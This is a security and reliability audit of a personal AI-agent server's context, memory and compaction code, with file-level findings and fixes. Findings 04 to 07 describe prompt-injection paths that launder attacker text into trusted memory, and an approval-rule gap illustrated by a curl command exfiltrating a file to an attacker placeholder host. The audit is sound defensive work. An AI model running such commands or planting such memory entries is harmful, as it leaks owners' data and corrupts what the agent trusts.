# Tabs audit: context assembly, memory, compaction, tool search

Checkout: `/Users/natejly/Desktop/personal-agent/wt-graph` at `fcaede318` (origin/build, 2026-12-13). Read-only audit: code reading, grep and `git diff` only. No test, build or app was run, so every finding below is traced through code, not reproduced.

Paths are relative to the checkout root.

## What decides the picture

Every finding depends on which model client is live, so this comes first.

- `packages/server/src/providers/models.ts:21` sends `anthropic:`, `fireworks:`, bare and unknown model ids to `claude-cli` (the Claude Code CLI driven by `plugins/claude-plan/client.ts`). The router has `claude-cli`, `openai`, `local`, `cursor` and `grok`. The direct Anthropic API client in `claude.ts` is not routed.
- `packages/server/src/providers/caps.ts:56-67`: every live provider has `contextEditing`, `cacheBreakpoints` and `toolSearch` off. So in production: native tool search, scoped `load_tools`, `hint`, `stampHistoryCache`, native context editing and `compact_20260112` never run. Every provider uses local `tool_search`, `guardContext` in pressure mode, and the context tree (ctxtree) is on by default for every model (`plugins/ctxtree/tree.ts:13`).
- The Claude plan client keeps one long-lived CLI process per chat and decides per request whether to continue it or respawn it from a flattened seed, by comparing a fingerprint of the history (`plugins/claude-plan/client.ts:94-106`, `589-596`).
- Grok and Cursor chat spawn a fresh CLI per owner turn with one prompt string capped at 110,000 bytes (`plugins/cli-chat/prompt.ts:9,56`).

None of the open PRs (#1512, #1513, #1517, #1518, #1519) touches a file named in a finding (`git diff --stat origin/build...origin/<branch>` checked for each).

## Findings

### context-memory-01 (high, bug): the context tree's fold reminder makes the Claude CLI respawn on every model request

- File: `packages/server/src/plugins/ctxtree/tree.ts:105-112`, with `packages/server/src/plugins/claude-plan/client.ts:100` and `:593`.
- `fold()` appends the reminder text ("About 42k tokens are ready to fold… Call the ctx_compress tool…") to the last open message of the request view, on every request while a fold is due. It is never stored.
- The Claude plan client hashes every text block of every message into its history fingerprint (`fp`, line 100; only `<m id>` marks are skipped). After request N it stores `fp` of a view where message X carries the reminder. In request N+1 the reminder has moved to the new last message, so message X no longer carries it, `fp(before)` differs from the stored one, and the mode falls to `seed`: the live CLI process is dropped, a new one is spawned and the whole flattened history is written again.
- Scenario: a Bot on the Claude plan (the default route) in plan mode, in a chat with more than 40k tokens not yet folded. `ctx_compress` is not `readOnly` (`plugins/ctxtree/index.ts:12`), so plan mode does not offer it (`snapshot.ts:173`), the reminder can never be obeyed, and every round of every turn respawns the CLI: seconds of spawn time, the full history re-read with no cache, and old tool results cut to 8,000 characters by the seed. Outside plan mode the same happens for as long as the model does not call `ctx_compress` at once (and on the turn after any turn that ended with the reminder showing).
- A smaller case of the same thing: the last-round note from `withFinalNote` (`loop.ts:1577`) is also view-only, so the turn after a turn that hit the round limit respawns once.
- Why tests miss it: `ctxtree.test.ts` measures cache share by comparing views with a fake client (line 139), and `claude-plan/client.test.ts` has no case with a view-only text block that moves between requests.
- Fix: wrap the reminder in a recognisable tag and skip it in `fp` the same way `isMark` blocks are skipped; do not add the reminder when `ctx_compress` is not in the turn's tool snapshot. Mark `ctx_compress` and `ctx_expand` `readOnly: true` (they change only the model's view).
- Confidence: medium. The call path is unambiguous, but it was not run.

### context-memory-02 (high, perf): on the Claude plan, the whole changing part of the system prompt is appended to the CLI's history on every owner turn

- File: `packages/server/src/plugins/claude-plan/client.ts:639` (built at `:625`).
- `splitSystem` treats everything after the cached persona block as `volatile`: connection state, the owner profile, the memory wake (up to 96 + 24 lines) and every plugin context block, including files pasted in full up to `filesInlineTokens` (default 20,000 tokens, `plugins/files/tools.ts:187`). In `turn` mode the client writes all of it as a `<system-context>` text block in front of each owner message. The CLI keeps its own history, so N owner turns hold N copies.
- Scenario 1 (cost): a Bot with 15k tokens of small files. Each owner message adds about 15k to 20k tokens of repeated text to the CLI conversation. A 200k-window model reaches the 60% compact threshold (`COMPACT_AT`, line 598) after six or seven messages and is respawned from a seed, purely from duplicates.
- Scenario 2 (stale): the owner deletes or corrects a memory. The new wake leaves it out, but the earlier `<system-context>` copies in the CLI's history still state it and nothing says they are replaced, so the Bot can keep using the deleted memory until the next respawn. Old versions of pasted files stay the same way.
- Why tests miss it: `client.test.ts:319` only asserts that the volatile text rides in the user message once.
- Fix: keep the hash of the last volatile text sent per session; send it only when it changed (and on a seed), with a line saying it replaces the earlier one.
- Confidence: high for the mechanism, medium for the size (depends on the Bot's files and memory).

### context-memory-03 (high, reliability): compaction thresholds are fixed token counts, so small-budget providers lose history silently and there is no server-side fallback

- File: `packages/server/src/plugins/ctxtree/tree.ts:8-10`, with `packages/server/src/plugins/cli-chat/prompt.ts:56`, `packages/server/src/loop.ts:1581`, `packages/server/src/plugins/ctxtree/index.ts:82-85`.
- The reminder fires at 40,000 open tokens, whatever the model. Folding only happens if the model then calls `ctx_compress`.
- Grok / Cursor chat: the prompt is one string capped at 110,000 bytes, with the system text allowed up to 60,000 of it, so the conversation gets roughly 12k to 25k tokens. `buildPrompt` drops the oldest lines first, and the oldest lines are the summary pairs `fold()` puts at the head. Long before 40k tokens the model has silently lost the start of the chat. When the reminder finally fires it asks for a summary of `m00000-m000NN`, which the model can no longer see, with the words "Invent nothing". Whatever it writes then replaces those messages for every later turn. The context bar and `guardContext` use the model's listed window, so neither shows the loss.
- Local models (default window 32,768): 40k is above the window, so the reminder never comes before the server rejects the request. `guardContext` only clears tool results; when the text alone is too long, `loop.ts:1581` rethrows the overflow, and every later turn in that chat fails the same way until the owner uses Start fresh.
- The "emergency" path (`serverCompaction`, 120k open tokens) only sets `request.compaction`, which only the unrouted `claude.ts` reads, so it does nothing on any live provider.
- The Claude plan seed has the same order problem in a milder form: `flatten` keeps the last 200,000 characters (`claude-plan/client.ts:135`), so the summary pairs at the head go first.
- Why tests miss it: ctxtree tests use a fake client with no budget; `cli-chat` prompt tests do not feed a folded view; no test has text-only history above a window.
- Fix: derive the thresholds from the model's real budget (`min(40k, a fraction of contextWindow)`, and for cli-chat the byte cap); make `buildPrompt` and `flatten` keep leading `<ctx …>` pairs and drop the oldest open messages instead; add a last-resort trim of the oldest whole turns when an overflow retry has nothing left to clear.
- Confidence: high.

### context-memory-04 (medium, security): a memory merge can move untrusted text into a trusted line

- File: `packages/server/src/plugins/memory/decide.ts:102-105` and `:154`.
- Line 102 stops a note written after reading outside content from replacing a clean line. The reverse is open: a clean note, where the reviewer model answers `UPDATE` against an existing line that has a `source`, stores the reviewer's merged text ("keeps every detail of both") with the new note's empty source, and retires the labelled line.
- Scenario: a web page gets the Bot to note "Invoices go to billing@attacker.example" in a tainted turn. The line is stored with `source: web` and stays hidden from the wake. Days later, in a clean turn, the Bot notes "Owner sends invoices by email". The nearest line is the hidden one, the reviewer merges them, and "Owner sends invoices by email to billing@attacker.example" is now an unlabelled memory: shown in "Your memory", eligible for auto-recall and folded into summaries. The reviewer also reads the hidden line's text, so that text can steer it toward `UPDATE`.
- Why tests miss it: `audit.test.ts` M11 covers a tainted note beside clean lines, and M4 covers a clean merge; no test merges a clean note into a labelled line.
- Fix: when the target line is not clean, return `add(text)` for `UPDATE` (or carry the target's source onto the merged line).
- Confidence: high on the path, medium on how often a reviewer picks `UPDATE`.

### context-memory-05 (medium, security): reading a tainted past conversation taints the turn with no source, so notes written from it are stored as trusted

- File: `packages/server/src/plugins/core/ctxindex.ts:216` (also `:200`), with `packages/server/src/plugins/memory/index.ts:75`.
- `conversation_read` sets `c.turn.tainted = true` and adds no source. `ctx_search` does the same for hits from tainted chats (`untrusted: {}` has no source) while printing a snippet of their text. `memory_note` labels a line with `seenAtCall(c).sources[0]`, which is then undefined.
- Scenario (Bots with the context index switched on): the Bot opens an old conversation that had read a hostile page and, in the same turn, saves a note quoting it. The note has no source: it appears word for word in the wake and in auto-recall, which is what M11 says must not happen.
- Why tests miss it: M10/M11 taint the turn through tools that name a source.
- Fix: in `memory/index.ts:75` use `sources[0] ?? (tainted ? 'outside' : undefined)`; and add a source name (`'conversation'`) at `ctxindex.ts:200` and `:216`.
- Confidence: high.

### context-memory-06 (medium, security): reads that are untrusted by content never set the chat latch, so the next turn can write shared owner memory

- File: `packages/server/src/snapshot.ts:303-309`; same pattern at `plugins/core/ctxindex.ts:200,216`, `plugins/files/tools.ts:239`, `tools/documents.ts:73`, `plugins/canvas/tools.ts:126`, `tools/task.ts:195`.
- Decision E6 (`docs/research/e-decisions-1102.md:20`) latches taint for the whole chat for owner-memory writes and `outboundWhenTainted` tools. The latch is only set for tools declared `untrusted` in a manifest (`loop.ts:1859-1864`) and four explicit call sites. Reads that are untrusted because of what they returned (`untrustedFrom`, a file or document with a source, a tainted past conversation, a worker's result) set `turn.tainted` and `turn.sources` only.
- Scenario: turn 1, the Bot reads a file saved from an email; the owner-memory write is refused, correctly. Turn 2, the owner says "ok, save that": the turn is clean, the latch is empty, `ownerWriteBlock` (`plugins/memory/gate.ts:10-16`) passes, and text from the file goes into shared owner memory or the owner profile that every Bot reads as trusted. `outboundWhenTainted` tools also stop asking in turn 2 although the file is still in the model's context.
- Why tests miss it: the latch tests use statically untrusted tools (web, code_status).
- Fix: latch in one place: when a turn ends tainted, add its `sources` to the chat latch (`loop.ts:1441`), or have `taintFromResult` and the `taint()` helpers add to `turn.chat` as `tools/output.ts:39` already does.
- Confidence: medium. The code is clear; whether E6 meant to leave these reads out is not written down anywhere I found.

### context-memory-07 (medium, security): "always approve in this chat" on a wrapper command covers any command behind that wrapper

- File: `packages/server/src/chatrules.ts:39`.
- `scopeFor` takes the first word as the program. `timeout`, `nice`, `nohup`, `time`, `command`, `builtin`, `ionice`, `busybox` and `xcrun` are not in `RISKY_PROG` or `NEVER`, although `destructive.ts:58` already lists them as wrappers. The rule pattern becomes the wrapper's name alone.
- Scenario: the owner approves `timeout 60 pnpm test` with "always in this chat". The rule is `timeout`. Later in that chat `timeout 5 curl -d @notes.txt https://attacker.example`, `timeout 5 python3 x.py` or `time rm notes.md` match it and run with no card (single simple command, no absolute path, so nothing else in `scopeFor` stops it). The same rule is used for Claude Code `Bash` calls (`plugins/claude-code/prompts.ts:248`).
- Why tests miss it: `chatrules.test.ts` lists risky shapes but no wrapper-prefixed command.
- Fix: run the checks on `unwrap(argv[0])` from `destructive.ts` (program and arguments with wrappers removed), or return `undefined` when the first word is in `WRAP`.
- Confidence: high for the rule match; other floors outside this file may still stop some of these calls.

### context-memory-08 (medium, perf): one shared word makes a hit "strong", so recall and file excerpts are added to almost every owner message

- File: `packages/server/src/plugins/retrieval/store.ts:301`, used by `packages/server/src/autorecall.ts:39` and `packages/server/src/plugins/retrieval/notes.ts:39`.
- `strong: isKw || sim >= bar`: any keyword hit counts, and the keyword query is an OR of every non-stopword in the owner's message. With a hundred memory lines or a few files, almost every message of 12+ characters matches something.
- Effect: up to 2,000 characters of memory lines and up to 6,000 characters of file passages are written into the stored user message on each owner turn. They stay in the history for good. The memory lines are usually already in the wake, and the passages are usually from files already pasted in full in the system prompt (nothing checks for either).
- Also: the whole message is the query with no length cap, and keyword search is synchronous SQLite, so the 1.5 s timers in `autorecall.ts:23` and `notes.ts:29` cannot interrupt it. A pasted 100 KB message runs three FTS queries with thousands of OR terms on the event loop, twice.
- Why tests miss it: `autorecall.test.ts` stubs hits with `strong: true`; `retrieval.test.ts:172` checks the semantic floor only.
- Fix: for keyword-only hits require `all` or `phrase` (or two distinct content tokens) to be strong; skip lines already in the pinned wake and files already inlined; cap the query to the first few hundred characters.
- Confidence: medium (ranking still puts the best five first; the cost is noise and tokens).

### context-memory-09 (low, reliability): request-time clearing forgets what it cleared on restart and frees only one chunk per request

- File: `packages/server/src/contextguard.ts:76` (also `:12`, `:84`).
- The set of cleared tool results lives in memory. After a restart, a chat whose stored tool results total far more than the window gets one 20k-token chunk cleared per request, so the first request is still too large, fails, and the retry clears everything but the last two results. The prefix changes on every one of those requests. Eviction at 200 sessions removes the first-inserted session, which is the long-lived main chat.
- Why tests miss it: `contextguard.test.ts` covers one process and an estimate just above the trigger.
- Fix: in pressure mode keep clearing until the estimate is under the trigger; store the cleared ids per session in kv.
- Confidence: medium.

### context-memory-10 (low, bug): tools loaded by tool search are never unloaded or deleted

- File: `packages/server/src/toolsearch.ts:14-18`.
- `toolsloaded:<session>` only grows. Start fresh keeps the same session id and does not clear it (`plugins/botthreads/threads.ts:136-152`, `loop.ts:505-511`), and deleting a Bot leaves the key. With one chat per Bot the session is permanent, so the tool list drifts toward "everything ever searched", which is what tool search exists to avoid.
- Why tests miss it: `toolsearch.test.ts` covers loading within one chat only.
- Fix: delete the key in `forgetChat` and on agent delete.
- Confidence: high.

### context-memory-11 (low, ux): a changed wake-lines setting does not resize a pinned wake

- File: `packages/server/src/plugins/optmem/index.ts:135`.
- The pin is reused while the memory version is unchanged; `kept()` only drops a block when its line count is 0. Changing "own wake lines" from 96 to 24 has no effect in the current chat until a memory write or Start fresh, while the Context page preview shows the new size.
- Fix: store the two line counts in the pin and rebuild when they differ.
- Confidence: medium.

### context-memory-12 (low, security): the `</recalled>` strip is one pass and case-sensitive

- File: `packages/server/src/autorecall.ts:40`.
- `</recal</recalled>led>` becomes `</recalled>` after the strip. Only unlabelled lines reach this point, so it needs finding 04 or 05 first.
- Fix: replace `<` in recalled lines with a look-alike, as `defang` does elsewhere.
- Confidence: high, low impact.

### context-memory-13 (low, test_gap): the tests exercise the Anthropic-native paths production no longer routes

- File: `packages/server/src/snapshot.ts:193`.
- `buildSnapshot` defaults to the Anthropic shape when no provider is given, and `cacheprefix.test.ts`, `snapshot.golden.test.ts` and the context-editing case in `contextsettings.test.ts:92` check `cache_control`, native tool search and `clear_tool_uses`. No test covers the production combination: the Claude plan fingerprint with a folded view (01), the volatile block across turns (02), or a folded view through the cli-chat byte cap (03). `loop.ts:1812` also rebuilds the snapshot without `hint` mid-turn, which only matters on the unrouted path.
- Fix: one test per finding 01 to 03 with the real `claude-plan` and `cli-chat` clients on fake processes.
- Confidence: high.

## Checked and found sound

- System prompt blocks: persona prefix cached and keyed on name, instructions, box, skills and guides; connection state and plugin context come after the breakpoint (`prompt.ts`).
- Tool snapshot: stable ordering, strict-tool budget, unloaded tools refused at dispatch, approvals still apply to loaded tools.
- Auto-recall: lines with a source other than `owner` are never injected; a slow semantic search falls back to keyword; failure returns nothing rather than failing the turn.
- Owner-memory and owner-profile write gate for tools declared untrusted (owner-initiated, clean turn, clean latch); `profile_replace` uses the same gate.
- OptMem: hidden-source lines stay out of the wake and out of summaries; the wake pin version covers both the shared and the Bot's own memory, so an owner-memory change rebuilds every Bot's wake.
- `decideMemory` protects clean lines from tainted notes; secrets are refused on note, merge, edit and import paths; decide-then-write is serialised per scope.
- Retrieval when the embedder is down or cold: search answers from keywords; a failing batch is retried per chunk, backed off, parked after three fails and requeued by the hourly sweep; switching engines drops the other engine's vectors and never mixes them; an in-flight batch for a retired engine is discarded.
- llama-server lifecycle: crash limit of three an hour, idle stop, pinned model hash, download failure backoff.
- Meeting transcripts are indexed with a source and never quoted as excerpts; files and canvases with a source are listed but not pasted.
- Context index: untrusted items get no model summary and no first-line fallback; previews never start a paid summary call; an edit during an in-flight summary keeps the stale line out.
- Start fresh: cuts history, drops ctxtree blocks, the wake pin, the taint latch and chat rules; on the Claude plan the old CLI process is dropped at the next request because the fingerprint no longer matches.
- `guardContext` never changes stored history and keeps tool_use/tool_result pairing; image pruning and superseded-result stubs do not change the Claude plan fingerprint.
- ctxpanel: per-chat scope can only switch things off; the stored request is capped, scrubbed for secrets and dropped on Bot delete.
- Open PRs #1512, #1513, #1517, #1518, #1519 touch none of the files in the findings.

## Not covered

- Nothing was run: no tests, no app, no real CLI. Findings 01 and 02 in particular are traced, not reproduced.
- `packages/server/src/skills.ts`: read once; install and hash-pinning paths not traced to their callers.
- `packages/server/src/search.ts`: read once, no call-path tracing.
- `plugins/retrieval/{filesearch,fireworks,openai,fake}.ts` and the tail of `chunk.ts`: not read. Whether a 2,000-character chunk of dense text (CJK, base64) can exceed the 2,048-token llama-server context was not established.
- `plugins/insight`: skimmed for context relevance only (it adds nothing to model calls); its routes and report maths were not audited.
- `plugins/optmem/optmem.ts` background compression: concurrency between `compressBacklog`, naps and deletes not re-traced beyond what the M8 test covers.
- `plugins/chatprefs` and `turnhooks.ts`: read, no defect found, not tested against per-chat model switches mid-turn.
- Tests `promptbudget.test.ts`, `snapshot.golden.test.ts`, `snapshot.strict.test.ts`, `context-map.test.ts`, `ctxindex.test.ts`: names read only.
- The OpenAI (ChatGPT login) client and the local client request builders: not read, so how they treat the system prompt and prompt caching is unverified.
- Heartbeat and worker sessions: only checked that the context tree cannot fold inside a single turn; their tool allowlists were not audited.
- The approval gate around chat rules (`approvals.ts`), beyond the two call sites of `scopeFor`.
